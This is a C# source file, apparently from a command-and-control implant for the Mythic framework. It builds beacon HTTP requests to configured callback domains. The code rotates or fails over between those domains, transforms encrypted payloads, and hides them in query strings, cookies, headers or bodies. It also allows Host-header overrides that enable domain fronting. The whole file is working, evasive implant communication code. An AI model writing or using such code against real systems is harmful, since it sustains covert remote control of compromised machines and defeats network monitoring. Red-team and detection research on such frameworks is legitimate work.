using System.Text;

namespace Agent.Profiles
{
    /// <summary>
    /// Builds HTTP requests for the httpx profile and tracks domain rotation/failover state.
    /// </summary>
    internal sealed class HttpxRequestBuilder
    {
        private const int MaxNonBodyGetBytes = 2000;

        private readonly string[] _domains;
        private readonly string _rotation;
        private readonly int _failoverThreshold;
        private readonly HttpxVariationConfig _getVariation;
        private readonly HttpxVariationConfig _postVariation;
        private readonly Func<int, int> _randomNext;
        private readonly object _stateLock = new();

        private int _currentDomainIndex;
        private int _consecutiveFailures;

        public HttpxRequestBuilder(HttpxProfileConfig config, Func<int, int>? randomNext = null)
        {
            ArgumentNullException.ThrowIfNull(config);
            _domains = config.CallbackDomains
                .Where(d => !string.IsNullOrWhiteSpace(d))
                .Select(d => d.Trim())
                .ToArray();
            _rotation = string.IsNullOrWhiteSpace(config.DomainRotation)
                ? "fail-over"
                : config.DomainRotation.Trim().ToLowerInvariant();
            _failoverThreshold = Math.Max(1, config.FailoverThreshold);
            _getVariation = config.GetVariation ?? new HttpxVariationConfig();
            _postVariation = config.PostVariation ?? new HttpxVariationConfig();
            _randomNext = randomNext ?? Random.Shared.Next;
        }

        public (HttpxVariationConfig Variation, byte[] TransformedBytes) PreparePayload(byte[] encryptedBytes, bool isPollOnly)
        {
            HttpxVariationConfig variation = SelectInitialVariation(isPollOnly);
            byte[] transformed = HttpxTransforms.ApplyClientTransforms(encryptedBytes, variation.ClientTransforms);

            if (ShouldUpgradeToPost(isPollOnly, variation, transformed.Length))
            {
                variation = _postVariation;
                transformed = HttpxTransforms.ApplyClientTransforms(encryptedBytes, variation.ClientTransforms);
            }

            return (variation, transformed);
        }

        public HttpRequestMessage BuildRequest(HttpxVariationConfig variation, byte[] transformedBytes)
        {
            ArgumentNullException.ThrowIfNull(variation);
            if (_domains.Length == 0)
            {
                throw new InvalidOperationException("httpx profile has no configured callback domains.");
            }

            if (variation.Uris.Length == 0)
            {
                throw new InvalidOperationException("httpx variation has no configured URIs.");
            }

            string domain = SelectDomain();
            string uri = variation.Uris.Length == 1
                ? variation.Uris[0]
                : variation.Uris[_randomNext(variation.Uris.Length)];
            string location = variation.MessageLocation?.Trim().ToLowerInvariant() ?? string.Empty;
            string url = BuildUrl(domain, uri, variation, location, transformedBytes);

            string verb = string.IsNullOrWhiteSpace(variation.Verb) ? "GET" : variation.Verb.Trim().ToUpperInvariant();
            var request = new HttpRequestMessage(new HttpMethod(verb), url);

            if (location is "" or "body")
            {
                request.Content = new ByteArrayContent(transformedBytes);
            }

            Dictionary<string, string> headers = MergeHeaders(domain, variation, location, transformedBytes);
            ApplyHeaders(request, headers);
            return request;
        }

        public void RecordSuccess()
        {
            lock (_stateLock)
            {
                if (_rotation == "fail-over")
                {
                    _consecutiveFailures = 0;
                }
            }
        }

        public void RecordFailure()
        {
            lock (_stateLock)
            {
                if (_rotation != "fail-over" || _domains.Length <= 1)
                {
                    return;
                }

                _consecutiveFailures++;
                if (_consecutiveFailures >= _failoverThreshold)
                {
                    _consecutiveFailures = 0;
                    _currentDomainIndex = (_currentDomainIndex + 1) % _domains.Length;
                }
            }
        }

        private HttpxVariationConfig SelectInitialVariation(bool isPollOnly)
        {
            if (isPollOnly && _getVariation.IsConfigured)
            {
                return _getVariation;
            }

            if (_postVariation.IsConfigured)
            {
                return _postVariation;
            }

            return _getVariation;
        }

        private bool ShouldUpgradeToPost(bool isPollOnly, HttpxVariationConfig current, int transformedLength)
        {
            if (!isPollOnly || ReferenceEquals(current, _postVariation) || !_postVariation.IsConfigured)
            {
                return false;
            }

            string location = current.MessageLocation?.Trim().ToLowerInvariant() ?? string.Empty;
            return location is "query" or "header" or "cookie" && transformedLength > MaxNonBodyGetBytes;
        }

        private string SelectDomain()
        {
            lock (_stateLock)
            {
                if (_domains.Length == 1)
                {
                    return _domains[0];
                }

                int index = _rotation switch
                {
                    "random" => _randomNext(_domains.Length),
                    "round-robin" => AdvanceRoundRobin(),
                    _ => _currentDomainIndex,
                };

                return _domains[index];
            }
        }

        private int AdvanceRoundRobin()
        {
            int current = _currentDomainIndex;
            _currentDomainIndex = (_currentDomainIndex + 1) % _domains.Length;
            return current;
        }

        private static string BuildUrl(
            string domain,
            string uri,
            HttpxVariationConfig variation,
            string location,
            byte[] transformedBytes)
        {
            string baseUrl = $"{domain.TrimEnd('/')}/{uri.TrimStart('/')}";
            var queryParts = new List<string>(variation.ClientParameters.Length + 1);

            foreach (KeyValuePair<string, string> param in variation.ClientParameters)
            {
                queryParts.Add($"{Uri.EscapeDataString(param.Key)}={Uri.EscapeDataString(param.Value)}");
            }

            if (location == "query")
            {
                string encoded = Uri.EscapeDataString(Encoding.UTF8.GetString(transformedBytes));
                queryParts.Add($"{Uri.EscapeDataString(variation.MessageName)}={encoded}");
            }

            if (queryParts.Count == 0)
            {
                return baseUrl;
            }

            char separator = baseUrl.Contains('?', StringComparison.Ordinal) ? '&' : '?';
            return $"{baseUrl}{separator}{string.Join('&', queryParts)}";
        }

        private static Dictionary<string, string> MergeHeaders(
            string domain,
            HttpxVariationConfig variation,
            string location,
            byte[] transformedBytes)
        {
            var merged = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
            foreach (KeyValuePair<string, string> header in variation.ClientHeaders)
            {
                merged[header.Key] = header.Value;
            }

            string trimmedDomain = domain.TrimEnd('/');
            foreach (HttpxDomainHeaders entry in variation.DomainSpecificHeaders)
            {
                if (!string.Equals(entry.Domain, domain, StringComparison.OrdinalIgnoreCase) &&
                    !string.Equals(entry.Domain.TrimEnd('/'), trimmedDomain, StringComparison.OrdinalIgnoreCase))
                {
                    continue;
                }

                foreach (KeyValuePair<string, string> header in entry.Headers)
                {
                    merged[header.Key] = header.Value;
                }
            }

            if (location == "cookie")
            {
                // Do not URL-escape: MythicC2Profiles/httpx reads raw Cookie.Value without unescaping.
                string pair = $"{variation.MessageName}={Encoding.UTF8.GetString(transformedBytes)}";
                merged["Cookie"] = merged.TryGetValue("Cookie", out string? existing) && !string.IsNullOrEmpty(existing)
                    ? $"{existing}; {pair}"
                    : pair;
            }
            else if (location == "header")
            {
                merged[variation.MessageName] = Encoding.UTF8.GetString(transformedBytes);
            }

            return merged;
        }

        private static void ApplyHeaders(HttpRequestMessage request, Dictionary<string, string> headers)
        {
            foreach (KeyValuePair<string, string> header in headers)
            {
                if (string.Equals(header.Key, "Content-Length", StringComparison.OrdinalIgnoreCase))
                {
                    continue;
                }

                if (string.Equals(header.Key, "Host", StringComparison.OrdinalIgnoreCase))
                {
                    request.Headers.Host = header.Value;
                    continue;
                }

                if (header.Key.StartsWith("Content-", StringComparison.OrdinalIgnoreCase))
                {
                    request.Content?.Headers.TryAddWithoutValidation(header.Key, header.Value);
                    continue;
                }

                request.Headers.TryAddWithoutValidation(header.Key, header.Value);
            }
        }
    }
}
